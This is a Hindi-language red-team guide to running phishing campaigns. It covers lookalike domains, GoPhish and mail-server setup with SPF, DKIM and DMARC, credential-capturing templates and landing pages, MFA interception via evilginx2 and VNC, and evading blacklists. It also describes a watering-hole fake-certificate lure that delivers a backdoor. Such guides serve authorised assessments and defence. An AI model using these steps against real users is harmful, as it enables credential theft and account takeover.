# <span class="translation-source-anchor" id="phishing-methodology"></span>फ़िशिंग कार्यप्रणाली

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="methodology"></span>कार्यप्रणाली

1. पीड़ित की जानकारी जुटाएँ
   1. **पीड़ित का डोमेन** चुनें।
   2. कुछ बुनियादी वेब जाँच करें, **पीड़ित द्वारा इस्तेमाल किए जाने वाले लॉगिन पोर्टल खोजें** और **तय करें** कि आप किसका **प्रतिरूपण** करेंगे।
   3. **OSINT** का इस्तेमाल करके **ईमेल पते खोजें**।
2. वातावरण तैयार करें
   1. फ़िशिंग आकलन के लिए इस्तेमाल करने वाला **डोमेन खरीदें**
   2. ईमेल सेवा से जुड़े रिकॉर्ड (SPF, DMARC, DKIM, rDNS) **कॉन्फ़िगर करें**
   3. VPS पर **gophish** कॉन्फ़िगर करें
3. अभियान तैयार करें
   1. **ईमेल टेम्पलेट** तैयार करें
   2. क्रेडेंशियल चुराने के लिए **वेब पेज** तैयार करें
4. अभियान शुरू करें!

## <span class="translation-source-anchor" id="generate-similar-domain-names-or-buy-a-trusted-domain"></span>मिलते-जुलते डोमेन नाम बनाएँ या कोई भरोसेमंद डोमेन खरीदें

### <span class="translation-source-anchor" id="domain-name-variation-techniques"></span>डोमेन नाम में बदलाव की तकनीकें

- **कीवर्ड**: डोमेन नाम में मूल डोमेन का कोई महत्वपूर्ण **कीवर्ड** **शामिल होता है** (उदाहरण: zelster.com-management.com)।<sup>[[1]](#references)</sup>
- **हाइफ़न वाला सबडोमेन**: सबडोमेन में **डॉट की जगह हाइफ़न** लगाएँ (उदाहरण: www-zelster.com)।
- **नया TLD**: **नए TLD** वाला वही डोमेन (उदाहरण: zelster.org)
- **होमोग्लिफ़**: डोमेन नाम के किसी अक्षर को **दिखने में मिलते-जुलते अक्षरों** से **बदलें** (उदाहरण: zelfser.com)।


{{#ref}}
homograph-attacks.md
{{#endref}}
- **अक्षर उलट-पुलट:** डोमेन नाम में **दो अक्षरों की जगह बदलें** (उदाहरण: zelsetr.com)।
- **एकवचन/बहुवचन बनाना**: डोमेन नाम के अंत में “s” जोड़ें या हटाएँ (उदाहरण: zeltsers.com)।
- **अक्षर हटाना**: डोमेन नाम से एक अक्षर **हटाएँ** (उदाहरण: zelser.com)।
- **अक्षर दोहराना:** डोमेन नाम के किसी एक अक्षर को **दोहराएँ** (उदाहरण: zeltsser.com)।
- **प्रतिस्थापन**: होमोग्लिफ़ जैसा, लेकिन कम छिपा हुआ। यह डोमेन नाम के किसी एक अक्षर को बदल देता है, संभवतः कीबोर्ड पर मूल अक्षर के पास वाले अक्षर से (उदा., zektser.com)।
- **सबडोमेन बनाना**: डोमेन नाम के अंदर एक **बिंदु** जोड़ें (उदा., ze.lster.com)।
- **अक्षर जोड़ना**: यह डोमेन नाम में **एक अक्षर जोड़ता है** (उदा., zerltser.com)।
- **बिंदु छूटना**: TLD को डोमेन नाम के अंत में जोड़ें। (उदा., zelstercom.com)

**स्वचालित टूल**

- [**dnstwist**](https://github.com/elceef/dnstwist)
- [**urlcrazy**](https://github.com/urbanadventurer/urlcrazy)

**वेबसाइटें**

- [https://dnstwist.it/](https://dnstwist.it)
- [https://dnstwister.report/](https://dnstwister.report)
- [https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/](https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/)

### <span class="translation-source-anchor" id="bitflipping"></span>बिट फ़्लिपिंग

इस बात की **संभावना होती है कि संग्रहित या संचारित किए जा रहे कुछ बिट विभिन्न कारकों, जैसे सौर ज्वालाओं, कॉस्मिक किरणों या हार्डवेयर की त्रुटियों के कारण अपने आप पलट जाएँ**।

जब इस अवधारणा को **DNS अनुरोधों पर लागू किया जाता है**, तो संभव है कि **DNS सर्वर को प्राप्त डोमेन** उस डोमेन से अलग हो, जिसका मूल रूप से अनुरोध किया गया था।

उदाहरण के लिए, "windows.com" डोमेन में एक बिट बदलने से यह "windnws.com" बन सकता है।

हमलावर **पीड़ित के डोमेन से मिलते-जुलते कई बिट-फ़्लिपिंग डोमेन पंजीकृत करके इसका फ़ायदा उठा सकते हैं**। उनका इरादा वैध उपयोगकर्ताओं को अपने बुनियादी ढाँचे पर रीडायरेक्ट करना होता है।

अधिक जानकारी के लिए पढ़ें [https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/)।<sup>[[10]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="buy-a-trusted-domain"></span>विश्वसनीय डोमेन खरीदें

आप [https://www.expireddomains.net/](https://www.expireddomains.net) पर कोई ऐसा समाप्त हो चुका डोमेन खोज सकते हैं जिसका आप उपयोग कर सकें।\
यह सुनिश्चित करने के लिए कि आप जो समाप्त हो चुका डोमेन खरीदने वाले हैं, उसका **SEO पहले से अच्छा है** , आप देख सकते हैं कि उसे कहाँ वर्गीकृत किया गया है:

- [http://www.fortiguard.com/webfilter](http://www.fortiguard.com/webfilter)
- [https://urlfiltering.paloaltonetworks.com/query/](https://urlfiltering.paloaltonetworks.com/query/)

## <span class="translation-source-anchor" id="discovering-emails"></span>ईमेल खोजें

- [https://github.com/laramies/theHarvester](https://github.com/laramies/theHarvester) (100% मुफ़्त)
- [https://phonebook.cz/](https://phonebook.cz) (100% मुफ़्त)
- [https://maildb.io/](https://maildb.io)
- [https://hunter.io/](https://hunter.io)
- [https://anymailfinder.com/](https://anymailfinder.com)

अधिक वैध ईमेल पते **खोजने** या पहले से खोजे गए पतों को **सत्यापित करने** के लिए, आप यह जाँच सकते हैं कि पीड़ित के SMTP सर्वरों पर उन्हें ब्रूट-फ़ोर्स करके खोजा जा सकता है या नहीं। [ईमेल पता सत्यापित/खोजना सीखें](../../network-services-pentesting/pentesting-smtp/index.html#username-bruteforce-enumeration)।\
इसके अलावा, यह न भूलें कि यदि उपयोगकर्ता अपने ईमेल तक पहुँचने के लिए **किसी वेब पोर्टल का उपयोग करते हैं**, तो आप जाँच सकते हैं कि वह **उपयोगकर्ता नाम पर ब्रूट फ़ोर्स हमले** के प्रति असुरक्षित है या नहीं, और संभव होने पर उस भेद्यता का फ़ायदा उठा सकते हैं।

## <span class="translation-source-anchor" id="configuring-gophish"></span>GoPhish कॉन्फ़िगर करना

### <span class="translation-source-anchor" id="installation"></span>इंस्टॉलेशन

इसे [https://github.com/gophish/gophish/releases/tag/v0.11.0](https://github.com/gophish/gophish/releases/tag/v0.11.0) से डाउनलोड कर सकते हैं

इसे डाउनलोड करके `/opt/gophish` के अंदर अनज़िप करें और `/opt/gophish/gophish`\
 चलाएँ। आउटपुट में पोर्ट 3333 पर एडमिन उपयोगकर्ता के लिए एक पासवर्ड दिया जाएगा। इसलिए, उस पोर्ट तक पहुँचें और एडमिन पासवर्ड बदलने के लिए उन क्रेडेंशियल का उपयोग करें। आपको उस पोर्ट को लोकल मशीन पर टनल करना पड़ सकता है:

```bash
ssh -L 3333:127.0.0.1:3333 <user>@<ip>
```

### <span class="translation-source-anchor" id="configuration"></span>कॉन्फ़िगरेशन

**TLS प्रमाणपत्र कॉन्फ़िगरेशन**

इस चरण से पहले, आपको वह **डोमेन पहले ही खरीद लेना चाहिए** जिसका आप उपयोग करने जा रहे हैं, और उसे उस VPS के **IP पते** पर **पॉइंट** करना चाहिए जहाँ आप **gophish** कॉन्फ़िगर कर रहे हैं।

```bash
DOMAIN="<domain>"
wget https://dl.eff.org/certbot-auto
chmod +x certbot-auto
sudo apt install snapd
sudo snap install core
sudo snap refresh core
sudo apt-get remove certbot
sudo snap install --classic certbot
sudo ln -s /snap/bin/certbot /usr/bin/certbot
certbot certonly --standalone -d "$DOMAIN"
mkdir /opt/gophish/ssl_keys
cp "/etc/letsencrypt/live/$DOMAIN/privkey.pem" /opt/gophish/ssl_keys/key.pem
cp "/etc/letsencrypt/live/$DOMAIN/fullchain.pem" /opt/gophish/ssl_keys/key.crt​
```

**मेल कॉन्फ़िगरेशन**

इंस्टॉल करना शुरू करें: `apt-get install postfix`

फिर इन फ़ाइलों में डोमेन जोड़ें:

- `/etc/postfix/virtual_domains`
- `/etc/postfix/transport`
- `/etc/postfix/virtual_regexp`

इसके बाद `/etc/postfix/main.cf` में इन वेरिएबल को भी बदलें:

`myhostname = <domain>`\
`mydestination = $myhostname, <domain>, localhost.com, localhost`

अंत में, **`/etc/hostname`** और **`/etc/mailname`** फ़ाइलों में अपने डोमेन का नाम डालें और **अपने VPS को रीस्टार्ट करें।**

अब `mail.<domain>` का एक **DNS A रिकॉर्ड** बनाएँ, जो VPS के **IP पते** पर पॉइंट करे, और **DNS MX** रिकॉर्ड बनाएँ, जो `mail.<domain>` पर पॉइंट करे।

अब ईमेल भेजकर परीक्षण करते हैं:

```bash
apt install mailutils
echo "This is the body of the email" | mail -s "This is the subject line" test@email.com
```

**Gophish कॉन्फ़िगरेशन**

gophish को बंद करें और इसे कॉन्फ़िगर करें।\
 `/opt/gophish/config.json` को नीचे दिए अनुसार बदलें (https के उपयोग पर ध्यान दें):

```bash
{
        "admin_server": {
                "listen_url": "127.0.0.1:3333",
                "use_tls": true,
                "cert_path": "gophish_admin.crt",
                "key_path": "gophish_admin.key"
        },
        "phish_server": {
                "listen_url": "0.0.0.0:443",
                "use_tls": true,
                "cert_path": "/opt/gophish/ssl_keys/key.crt",
                "key_path": "/opt/gophish/ssl_keys/key.pem"
        },
        "db_name": "sqlite3",
        "db_path": "gophish.db",
        "migrations_prefix": "db/db_",
        "contact_address": "",
        "logging": {
                "filename": "",
                "level": ""
        }
}
```

**gophish सेवा कॉन्फ़िगर करें**

gophish सेवा बनाने के लिए, ताकि इसे अपने-आप शुरू किया जा सके और एक सेवा के रूप में प्रबंधित किया जा सके, आप `/etc/init.d/gophish` फ़ाइल में नीचे दी गई सामग्री जोड़ सकते हैं:

```bash
#!/bin/bash
# /etc/init.d/gophish
# initialization file for stop/start of gophish application server
#
# chkconfig: - 64 36
# description: stops/starts gophish application server
# processname:gophish
# config:/opt/gophish/config.json
# From https://github.com/gophish/gophish/issues/586

# define script variables

processName=Gophish
process=gophish
appDirectory=/opt/gophish
logfile=/var/log/gophish/gophish.log
errfile=/var/log/gophish/gophish.error

start() {
    echo 'Starting '${processName}'...'
    cd ${appDirectory}
    nohup ./$process >>$logfile 2>>$errfile &
    sleep 1
}

stop() {
    echo 'Stopping '${processName}'...'
    pid=$(/bin/pidof ${process})
    kill ${pid}
    sleep 1
}

status() {
    pid=$(/bin/pidof ${process})
    if [["$pid" != ""| "$pid" != "" ]]; then
        echo ${processName}' is running...'
    else
        echo ${processName}' is not running...'
    fi
}

case $1 in
    start|stop|status) "$1" ;;
esac
```

सेवा का कॉन्फ़िगरेशन पूरा करें और इसकी जाँच इस तरह करें:

```bash
mkdir /var/log/gophish
chmod +x /etc/init.d/gophish
update-rc.d gophish defaults
#Check the service
service gophish start
service gophish status
ss -l | grep "3333\|443"
service gophish stop
```

## <span class="translation-source-anchor" id="configuring-mail-server-and-domain"></span>मेल सर्वर और डोमेन कॉन्फ़िगर करना

### <span class="translation-source-anchor" id="wait--be-legit"></span>इंतज़ार करें और वैध बने रहें

डोमेन जितना पुराना होगा, उसके स्पैम के रूप में पकड़े जाने की संभावना उतनी ही कम होगी। इसलिए फ़िशिंग आकलन से पहले जितना संभव हो उतना इंतज़ार करें (कम से कम 1 सप्ताह)। इसके अलावा, अगर आप प्रतिष्ठित क्षेत्र से जुड़ा कोई पेज डालते हैं, तो प्राप्त प्रतिष्ठा बेहतर होगी।

ध्यान दें कि भले ही आपको एक सप्ताह इंतज़ार करना पड़े, आप अभी सब कुछ कॉन्फ़िगर करना पूरा कर सकते हैं।

### <span class="translation-source-anchor" id="configure-reverse-dns-rdns-record"></span>रिवर्स DNS (rDNS) रिकॉर्ड कॉन्फ़िगर करें

ऐसा rDNS (PTR) रिकॉर्ड सेट करें जो VPS के IP पते को डोमेन नाम पर रिज़ॉल्व करे।

### <span class="translation-source-anchor" id="sender-policy-framework-spf-record"></span>Sender Policy Framework (SPF) रिकॉर्ड

आपको **नए डोमेन के लिए SPF रिकॉर्ड कॉन्फ़िगर करना होगा**। अगर आपको नहीं पता कि SPF रिकॉर्ड क्या होता है, तो [**यह पेज पढ़ें**](../../network-services-pentesting/pentesting-smtp/index.html#spf)।

आप अपनी SPF नीति बनाने के लिए [https://www.spfwizard.net/](https://www.spfwizard.net) का उपयोग कर सकते हैं (VPS मशीन का IP इस्तेमाल करें)।

![फ़िशिंग डोमेन के लिए SPF रिकॉर्ड बनाने हेतु SPF विज़ार्ड फ़ॉर्म](<../../images/image (1037).png>)

यह वह सामग्री है जिसे डोमेन के TXT रिकॉर्ड में सेट करना होगा:

```bash
v=spf1 mx a ip4:ip.ip.ip.ip ?all
```

### <span class="translation-source-anchor" id="domain-based-message-authentication-reporting--conformance-dmarc-record"></span>डोमेन-आधारित संदेश प्रमाणीकरण, रिपोर्टिंग और अनुरूपता (DMARC) रिकॉर्ड

आपको **नए डोमेन के लिए DMARC रिकॉर्ड कॉन्फ़िगर करना होगा**। अगर आपको नहीं पता कि DMARC रिकॉर्ड क्या होता है, तो [**यह पेज पढ़ें**](../../network-services-pentesting/pentesting-smtp/index.html#dmarc)।

आपको निम्नलिखित सामग्री के साथ होस्टनेम `_dmarc.<domain>` की ओर संकेत करने वाला एक नया DNS TXT रिकॉर्ड बनाना होगा:

```bash
v=DMARC1; p=none
```

### <span class="translation-source-anchor" id="domainkeys-identified-mail-dkim"></span>डोमेनकीज़ आइडेंटिफ़ाइड मेल (DKIM)

आपको **नए डोमेन के लिए DKIM कॉन्फ़िगर करना होगा**। अगर आपको नहीं पता कि DKIM रिकॉर्ड क्या होता है, तो [**यह पेज पढ़ें**](../../network-services-pentesting/pentesting-smtp/index.html#dkim)।

यह ट्यूटोरियल इस पर आधारित है: [https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy)।<sup>[[5]](#references)</sup>

> [!TIP]
> आपको DKIM कुंजी से बनने वाले दोनों B64 मानों को जोड़ना होगा:
>
> ```
> v=DKIM1; h=sha256; k=rsa; p=MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA0wPibdqPtzYk81njjQCrChIcHzxOp8a1wjbsoNtka2X9QXCZs+iXkvw++QsWDtdYu3q0Ofnr0Yd/TmG/Y2bBGoEgeE+YTUG2aEgw8Xx42NLJq2D1pB2lRQPW4IxefROnXu5HfKSm7dyzML1gZ1U0pR5X4IZCH0wOPhIq326QjxJZm79E1nTh3xj" "Y9N/Dt3+fVnIbMupzXE216TdFuifKM6Tl6O/axNsbswMS1TH812euno8xRpsdXJzFlB9q3VbMkVWig4P538mHolGzudEBg563vv66U8D7uuzGYxYT4WS8NVm3QBMg0QKPWZaKp+bADLkOSB9J2nUpk4Aj9KB5swIDAQAB
> ```

### <span class="translation-source-anchor" id="test-your-email-configuration-score"></span>अपने ईमेल कॉन्फ़िगरेशन का स्कोर जाँचें

आप यह काम [https://www.mail-tester.com/](https://www.mail-tester.com) का उपयोग करके कर सकते हैं।\
बस पेज खोलें और उनके दिए गए पते पर एक ईमेल भेजें:

```bash
echo "This is the body of the email" | mail -s "This is the subject line" test-iimosa79z@srv1.mail-tester.com
```

आप `check-auth@verifier.port25.com` पर ईमेल भेजकर और **जवाब पढ़कर** भी **अपने ईमेल कॉन्फ़िगरेशन की जाँच** कर सकते हैं (इसके लिए आपको पोर्ट **25** **खोलना** होगा और फ़ाइल _/var/mail/root_ में जवाब देखना होगा अगर आप ईमेल root के रूप में भेजते हैं)।\
जाँचें कि आपने सभी परीक्षण पास कर लिए हैं:

```bash
==========================================================
Summary of Results
==========================================================
SPF check:          pass
DomainKeys check:   neutral
DKIM check:         pass
Sender-ID check:    pass
SpamAssassin check: ham
```

आप **अपने नियंत्रण वाले Gmail खाते पर संदेश** भी भेज सकते हैं और अपने Gmail इनबॉक्स में **ईमेल के हेडर** जाँच सकते हैं। `dkim=pass` `Authentication-Results` हेडर फ़ील्ड में मौजूद होना चाहिए।

```
Authentication-Results: mx.google.com;
       spf=pass (google.com: domain of contact@example.com designates --- as permitted sender) smtp.mail=contact@example.com;
       dkim=pass header.i=@example.com;
```

### <span class="translation-source-anchor" id="removing-from-spamhouse-blacklist"></span>स्पैमहाउस ब्लैकलिस्ट से हटाना

[www.mail-tester.com](https://www.mail-tester.com) पेज आपको बता सकता है कि आपका डोमेन स्पैमहाउस द्वारा ब्लॉक किया जा रहा है या नहीं। आप अपने डोमेन/IP को हटाने का अनुरोध यहाँ कर सकते हैं: ​[https://www.spamhaus.org/lookup/](https://www.spamhaus.org/lookup/)

### <span class="translation-source-anchor" id="removing-from-microsoft-blacklist"></span>माइक्रोसॉफ़्ट ब्लैकलिस्ट से हटाना

​​आप अपने डोमेन/IP को हटाने का अनुरोध [https://sender.office.com/](https://sender.office.com) पर कर सकते हैं।

## <span class="translation-source-anchor" id="create--launch-gophish-campaign"></span>GoPhish अभियान बनाएँ और शुरू करें

### <span class="translation-source-anchor" id="sending-profile"></span>भेजने की प्रोफ़ाइल

- भेजने वाले की प्रोफ़ाइल पहचानने के लिए कोई **नाम सेट करें**
- तय करें कि आप किस खाते से फ़िशिंग ईमेल भेजेंगे। सुझाव: _noreply, support, servicedesk, salesforce..._
- आप उपयोगकर्ता नाम और पासवर्ड खाली छोड़ सकते हैं, लेकिन "Ignore Certificate Errors" पर निशान लगाना सुनिश्चित करें

![GoPhish अभियान बनाएँ और लॉन्च करें - भेजने की प्रोफ़ाइल: आप उपयोगकर्ता नाम और पासवर्ड खाली छोड़ सकते हैं, लेकिन "Ignore Certificate Errors" पर निशान लगाना सुनिश्चित करें](<../../images/image (253) (1) (2) (1) (1) (2) (2) (3) (3) (5) (3) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (10) (15) (2).png>)

> [!TIP]
> यह जाँचने के लिए कि सब कुछ काम कर रहा है, "**परीक्षण ईमेल भेजें**" सुविधा का उपयोग करने की सिफ़ारिश की जाती है।\
> मेरा सुझाव है कि परीक्षण करते समय ब्लैकलिस्ट होने से बचने के लिए **परीक्षण ईमेल 10min मेल पतों पर भेजें**।

### <span class="translation-source-anchor" id="email-template"></span>ईमेल टेम्पलेट

- टेम्पलेट की **पहचान के लिए कोई नाम** सेट करें
- फिर एक **विषय** लिखें (कुछ भी अजीब नहीं, बस ऐसा विषय जिसे आप किसी सामान्य ईमेल में पढ़ने की उम्मीद कर सकते हैं)
- सुनिश्चित करें कि आपने "**ट्रैकिंग इमेज जोड़ें**" पर निशान लगाया है
- **ईमेल टेम्पलेट** लिखें (आप निम्न उदाहरण की तरह वैरिएबल का उपयोग कर सकते हैं):

```html
<html>
<head>
    <title></title>
</head>
<body>
<p class="MsoNormal"><span style="font-size:10.0pt;font-family:&quot;Verdana&quot;,sans-serif;color:black">Dear {{.FirstName}} {{.LastName}},</span></p>
<br />
Note: We require all user to login an a very suspicios page before the end of the week, thanks!<br />
<br />
Regards,</span></p>

WRITE HERE SOME SIGNATURE OF SOMEONE FROM THE COMPANY

<p>{{.Tracker}}</p>
</body>
</html>
```

ध्यान दें कि **ईमेल की विश्वसनीयता बढ़ाने के लिए**, क्लाइंट के किसी ईमेल के हस्ताक्षर का उपयोग करने की सिफ़ारिश की जाती है। सुझाव:

- किसी **मौजूद न होने वाले पते** पर ईमेल भेजें और देखें कि जवाब में कोई हस्ताक्षर है या नहीं।
- info@ex.com या press@ex.com या public@ex.com जैसे **सार्वजनिक ईमेल पतों** को खोजें, उन पर ईमेल भेजें और जवाब की प्रतीक्षा करें।
- किसी **खोजे गए वैध ईमेल पते** से संपर्क करने की कोशिश करें और जवाब की प्रतीक्षा करें

![भेजने की प्रोफ़ाइल - ईमेल टेम्पलेट: किसी खोजे गए वैध ईमेल पते से संपर्क करने की कोशिश करें और जवाब की प्रतीक्षा करें](<../../images/image (80).png>)

> [!TIP]
> ईमेल टेम्पलेट आपको **भेजने के लिए फ़ाइलें संलग्न करने** की सुविधा भी देता है। यदि आप विशेष रूप से तैयार की गई फ़ाइलों/दस्तावेज़ों का उपयोग करके NTLM चुनौतियाँ भी चुराना चाहते हैं, तो [यह पृष्ठ पढ़ें](../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md)।

### <span class="translation-source-anchor" id="landing-page"></span>लैंडिंग पेज

- एक **नाम** लिखें
- वेब पेज का **HTML कोड लिखें**। ध्यान दें कि आप वेब पेज **इंपोर्ट** कर सकते हैं।
- **सबमिट किया गया डेटा कैप्चर करें** और **पासवर्ड कैप्चर करें** को चुनें
- एक **रीडायरेक्शन** सेट करें

![ईमेल टेम्पलेट - लैंडिंग पेज: सबमिट किया गया डेटा कैप्चर करें और पासवर्ड कैप्चर करें को चुनें](<../../images/image (826).png>)

> [!TIP]
> आमतौर पर आपको पेज के HTML कोड में बदलाव करने होंगे और स्थानीय स्तर पर कुछ परीक्षण करने होंगे (शायद किसी Apache सर्वर का उपयोग करके), **जब तक परिणाम आपको पसंद न आ जाएँ।** फिर उस HTML कोड को बॉक्स में लिखें।\
> ध्यान दें कि यदि आपको HTML के लिए **कुछ स्थिर संसाधनों** (शायद कुछ CSS और JS पेज) का उपयोग करना हो, तो उन्हें _**/opt/gophish/static/endpoint**_ में सहेज सकते हैं और फिर उन्हें _**/static/\<filename>**_ से एक्सेस कर सकते हैं

> [!TIP]
> रीडायरेक्शन के लिए, आप **उपयोगकर्ताओं को पीड़ित के वैध मुख्य वेब पेज पर रीडायरेक्ट कर सकते हैं** , या उदाहरण के लिए उन्हें _/static/migration.html_ पर रीडायरेक्ट कर सकते हैं, कुछ **स्पिनिंग व्हील (**[**https://loading.io/**](https://loading.io)**) 5 सेकंड तक दिखाएँ और फिर बताएँ कि प्रक्रिया सफल रही**।

### <span class="translation-source-anchor" id="users--groups"></span>उपयोगकर्ता और समूह

- नाम सेट करें
- **डेटा आयात करें** (ध्यान दें कि उदाहरण के लिए टेम्पलेट का उपयोग करने हेतु आपको प्रत्येक उपयोगकर्ता का पहला नाम, उपनाम और ईमेल पता चाहिए)

![लैंडिंग पेज - उपयोगकर्ता और समूह: डेटा आयात करें (ध्यान दें कि उदाहरण के लिए टेम्पलेट का उपयोग करने हेतु आपको प्रत्येक उपयोगकर्ता का पहला नाम, उपनाम और ईमेल पता चाहिए)](<../../images/image (163).png>)

### <span class="translation-source-anchor" id="campaign"></span>अभियान

अंत में, नाम, ईमेल टेम्पलेट, लैंडिंग पेज, URL, भेजने की प्रोफ़ाइल और समूह चुनकर एक अभियान बनाएँ। ध्यान दें कि URL वह लिंक होगा जो पीड़ितों को भेजा जाएगा।

ध्यान दें कि **भेजने की प्रोफ़ाइल से एक परीक्षण ईमेल भेजा जा सकता है, ताकि देखा जा सके कि अंतिम फ़िशिंग ईमेल कैसा दिखेगा**:

![उपयोगकर्ता और समूह - अभियान: ध्यान दें कि भेजने की प्रोफ़ाइल से एक परीक्षण ईमेल भेजा जा सकता है, ताकि देखा जा सके कि अंतिम फ़िशिंग ईमेल कैसा दिखेगा](<../../images/image (192).png>)

सब कुछ तैयार हो जाने पर, बस अभियान शुरू करें!

## <span class="translation-source-anchor" id="website-cloning"></span>वेबसाइट क्लोन करना

यदि किसी कारण से आप वेबसाइट क्लोन करना चाहते हैं, तो यह पेज देखें:


{{#ref}}
clone-a-website.md
{{#endref}}

## <span class="translation-source-anchor" id="c2-gated-certificate-repair-lure-on-a-compromised-site"></span>समझौता की गई साइट पर C2-नियंत्रित प्रमाणपत्र-मरम्मत का झाँसा

किसी वैध साइट पर इंजेक्ट किया गया JavaScript, वॉटरिंग-होल के झाँसे को केवल Windows उपयोगकर्ताओं और लक्षित होस्ट तक सीमित कर सकता है, फिर पेज बदलने से पहले ऑपरेटर एंडपॉइंट से संपर्क कर सकता है। देखे गए एक प्रवाह में, `GET /image-check?t=<datetime>` ने सर्वर को IP और भौगोलिक स्थान के आधार पर आगंतुकों का चयन करने दिया: **HTTP 200 मिलने पर असली पेज दिखा**, जबकि कोई जवाब न मिलने पर उसकी जगह स्थानीय भाषा में Chrome का नकली प्रमाणपत्र चेतावनी पेज आ गया। यह क्लाइंट-साइड पेज स्वैप है, ब्राउज़र की TLS त्रुटि नहीं; अनुपलब्ध C2 वाला पथ ही झाँसा है, इसलिए जाँच विफल होने पर पेज जस का तस नहीं रहता।<sup>[[16]](#references)</sup>

चेतावनी में मौजूद **प्रमाणपत्र इंस्टॉल करें** बटन ने JSON सहित `POST /report-url` भेजा, जिसमें `window.location.href` शामिल था, और MSI डाउनलोड शुरू किया। इंस्टॉलर को चलाने के लिए अब भी उपयोगकर्ता की आवश्यकता थी। चलाए जाने के बाद, बैकडोर ने `/register-ip` भेजा; इसके बाद सर्वर उस होस्ट पर अगली विज़िट में सामान्य-पेज वाला जवाब दे सकता था। ये तीन अनुरोध आगंतुक के चयन, क्लिक और निष्पादन में अंतर बताते हैं; केवल डाउनलोड से यह साबित नहीं होता कि इंस्टॉलर चला।<sup>[[16]](#references)</sup>

## <span class="translation-source-anchor" id="backdoored-documents--files"></span>बैकडोर वाले दस्तावेज़ और फ़ाइलें

कुछ फ़िशिंग आकलनों में (मुख्यतः रेड टीमों के लिए) आप **किसी तरह का बैकडोर रखने वाली फ़ाइलें भी भेजना चाहेंगे** (हो सकता है कोई C2, या शायद ऐसी कोई चीज़ जो प्रमाणीकरण शुरू कर दे)।\
कुछ उदाहरणों के लिए यह पेज देखें:


{{#ref}}
phishing-documents.md
{{#endref}}

## <span class="translation-source-anchor" id="phishing-mfa"></span>फ़िशिंग MFA

### <span class="translation-source-anchor" id="via-proxy-mitm"></span>प्रॉक्सी MitM के ज़रिए

पिछला हमला काफ़ी चतुर है, क्योंकि आप एक असली वेबसाइट का रूप धरते हैं और उपयोगकर्ता द्वारा दर्ज की गई जानकारी इकट्ठा करते हैं। दुर्भाग्य से, यदि उपयोगकर्ता ने सही पासवर्ड नहीं डाला या आपके नकली एप्लिकेशन में 2FA कॉन्फ़िगर है, तो **यह जानकारी आपको बहकाए गए उपयोगकर्ता का रूप धरने में मदद नहीं करेगी**।

यहीं [**evilginx2**](https://github.com/kgretzky/evilginx2) जैसे टूल, [**CredSniper**](https://github.com/ustayready/CredSniper) और [**muraena**](https://github.com/muraenateam/muraena) उपयोगी हैं। यह टूल आपको MitM जैसे हमले करने की सुविधा देता है। मूल रूप से, हमले का तरीका इस प्रकार है:

1. आप असली वेबपेज के लॉगिन फ़ॉर्म का **रूप धरते हैं**।
2. उपयोगकर्ता अपने **प्रमाण-पत्र** आपके नकली पेज पर **भेजता है** और टूल उन्हें असली वेबपेज पर भेजता है, **और जाँचता है कि प्रमाण-पत्र काम करते हैं या नहीं**।
3. यदि खाते में **2FA** कॉन्फ़िगर है, तो MitM पेज उसका अनुरोध करेगा और **उपयोगकर्ता के उसे दर्ज करते ही** , टूल उसे असली वेबपेज पर भेज देगा।
4. उपयोगकर्ता के प्रमाणित हो जाने पर, एक हमलावर के रूप में आप MitM के दौरान टूल के हर इंटरैक्शन में **प्रमाण-पत्र, 2FA, कुकी और अन्य सारी जानकारी हासिल कर चुके होंगे**।

### <span class="translation-source-anchor" id="via-vnc"></span>VNC के ज़रिए

क्या हो अगर मूल पेज जैसा दिखने वाला **दुर्भावनापूर्ण पेज पीड़ित को भेजने** के बजाय, आप उसे असली वेब पेज से जुड़े ब्राउज़र वाले **VNC सत्र में भेजें**? आप देख पाएँगे कि वह क्या करता है, पासवर्ड, इस्तेमाल किया गया MFA, कुकीज़ चुरा पाएँगे...\
आप यह [**EvilnVNC**](https://github.com/JoelGMSec/EvilnoVNC) से कर सकते हैं।<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="detecting-the-detection"></span>पता लगने का पता लगाना

ज़ाहिर है, यह जानने का एक सबसे अच्छा तरीका कि आप पकड़े गए हैं या नहीं, **ब्लैकलिस्ट में अपना डोमेन खोजना** है। अगर यह सूचीबद्ध है, तो किसी तरह आपके डोमेन को संदिग्ध के रूप में पहचान लिया गया है।\
यह जाँचने का एक आसान तरीका कि आपका डोमेन किसी ब्लैकलिस्ट में है या नहीं, इसका उपयोग करना है: [https://malwareworld.com/](https://malwareworld.com)

हालाँकि, यह जानने के दूसरे तरीके भी हैं कि पीड़ित **वास्तविक दुनिया में संदिग्ध फ़िशिंग गतिविधि की सक्रिय रूप से तलाश कर रहा है** , जैसा कि यहाँ समझाया गया है:


{{#ref}}
detecting-phising.md
{{#endref}}

आप पीड़ित के डोमेन **से मिलता-जुलता नाम वाला डोमेन खरीद** सकते हैं **और/या प्रमाणपत्र बना** सकते हैं, आपके नियंत्रण वाले डोमेन के किसी **सबडोमेन** के लिए, जिसमें पीड़ित के डोमेन का **कीवर्ड** **शामिल हो**। अगर **पीड़ित** उनसे किसी भी तरह की **DNS या HTTP गतिविधि** करता है, तो आपको पता चल जाएगा कि **वह संदिग्ध डोमेन सक्रिय रूप से खोज रहा है** और आपको बहुत सावधानी से काम लेना होगा।<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="evaluate-the-phishing"></span>फ़िशिंग का मूल्यांकन करें

यह जाँचने के लिए [**Phishious** ](https://github.com/Rices/Phishious)का उपयोग करें कि आपका ईमेल स्पैम फ़ोल्डर में जाएगा या ब्लॉक होगा अथवा सफल होगा।

